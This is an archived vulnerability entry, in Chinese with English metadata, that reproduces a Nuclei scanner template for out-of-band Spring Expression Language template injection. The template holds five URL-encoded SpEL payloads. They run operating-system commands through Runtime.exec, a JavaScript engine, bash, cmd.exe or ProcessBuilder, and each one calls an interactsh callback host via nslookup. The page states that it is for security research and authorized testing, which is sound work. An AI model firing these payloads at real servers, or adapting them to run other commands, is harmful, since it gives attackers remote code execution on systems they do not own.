---
title: 'spring-expression-oob: Spring Expression Language - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: Spring
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/spring-expression-oob.yaml
biupoc_url: https://poc.biu.life/ti/sEx3W0QtG8KDBF74jjm7pCCjeTziE-1CnJLzMRoK_DrkYbVpFKjjHP6H4DGmT89FqU9P68yawHW3PzD8GKhDbDr4em-IbAUnF95Rcqm8h6F7qkELfyJt3CQOaS4_hg
references:
- https://pentest-tools.com/vulnerabilities-exploits/spring-expression-language-out-of-band-template-injection_26560
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/spring-expression-oob.yaml
- https://xen0vas.github.io/Leveraging-the-SpEL-Injection-Vulnerability-to-get-RCE/
- https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spel-injection
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/Java/
- https://github.com/n0n4m3x41/CVE-2026-22738-POC
---

# spring-expression-oob: Spring Expression Language - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sEx3W0QtG8KDBF74jjm7pCCjeTziE-1CnJLzMRoK_DrkYbVpFKjjHP6H4DGmT89FqU9P68yawHW3PzD8GKhDbDr4em-IbAUnF95Rcqm8h6F7qkELfyJt3CQOaS4_hg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Spring
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Spring Expression Language (SpEL for short) is a powerful expression language that supports querying and manipulating an object graph at runtime. The language syntax is similar to Unified EL but offers additional features, most notably method invocation and basic string templating functionality.

## PoC

```yaml
id: spring-expression-oob

info:
  name: Spring Expression Language - Out of Band Template Injection
  author: ritikchaddha
  severity: high
  description: |
    The Spring Expression Language (SpEL for short) is a powerful expression language that supports querying and manipulating an object graph at runtime. The language syntax is similar to Unified EL but offers additional features, most notably method invocation and basic string templating functionality.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#spel---command-execution
  metadata:
    max-request: 1
  tags: spel,oob,ssti,oast,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "%24%7BT(java.lang.Runtime).getRuntime().exec(%22nslookup%20-type=SRV%20{{interactsh-url}}%22)%7D"
        - "%24%7B%27%27.getClass().forName(%27java.lang.Runtime%27).getMethods()%5B6%5D.invoke(%27%27.getClass().forName(%27java.lang.Runtime%27)).exec(%27nslookup%20-type=SRV%20{{interactsh-url}}%27)%7D"
        - "%24%7Brequest.getClass().forName(%22javax.script.ScriptEngineManager%22).newInstance().getEngineByName(%22js%22).eval(%22java.lang.Runtime.getRuntime().exec(%5C%22nslookup%20-type=SRV%20{{interactsh-url}}%5C%22)%22)%7D"
        - "%23%7Bsession.setAttribute(%22rtc%22,%22%22.getClass().forName(%22java.lang.Runtime%22).getDeclaredConstructors()%5B0%5D),%20session.getAttribute(%22rtc%22).setAccessible(true),%20session.getAttribute(%22rtc%22).newInstance().exec(%22%2Fbin%2Fbash%20-c%20nslookup%20-type=SRV%20{{interactsh-url}}%22)%7D"
        - "%24%7Brequest.setAttribute(%22c%22,%22%22.getClass().forName(%22java.util.ArrayList%22).newInstance()),%20request.getAttribute(%22c%22).add(%22cmd.exe%22),%20request.getAttribute(%22c%22).add(%22%2Fk%22),%20request.getAttribute(%22c%22).add(%22nslookup%20-type=SRV%20{{interactsh-url}}%22),%20request.setAttribute(%22a%22,%22%22.getClass().forName(%22java.lang.ProcessBuilder%22).getDeclaredConstructors()%5B0%5D.newInstance(request.getAttribute(%22c%22)).start()),%20request.getAttribute(%22a%22)%7D"

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a0047304502204575e0eb74881986b44a22f8a7bac0e3f0ef204e441f41e7a53a82b851e58deb022100fed893c44e02972e31a39914eb131a82b727fc912dbe82a686d243a201c6c2d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_spring-expression-oob-spring-expression-language-out-of-band-template-injection.yaml`](../../pocs/2025/2025_spring-expression-oob-spring-expression-language-out-of-band-template-injection.yaml)


## 参考链接

- https://pentest-tools.com/vulnerabilities-exploits/spring-expression-language-out-of-band-template-injection_26560
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/spring-expression-oob.yaml
- https://xen0vas.github.io/Leveraging-the-SpEL-Injection-Vulnerability-to-get-RCE/
- https://0xn3va.gitbook.io/cheat-sheets/framework/spring/spel-injection
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/Java/
- https://github.com/n0n4m3x41/CVE-2026-22738-POC
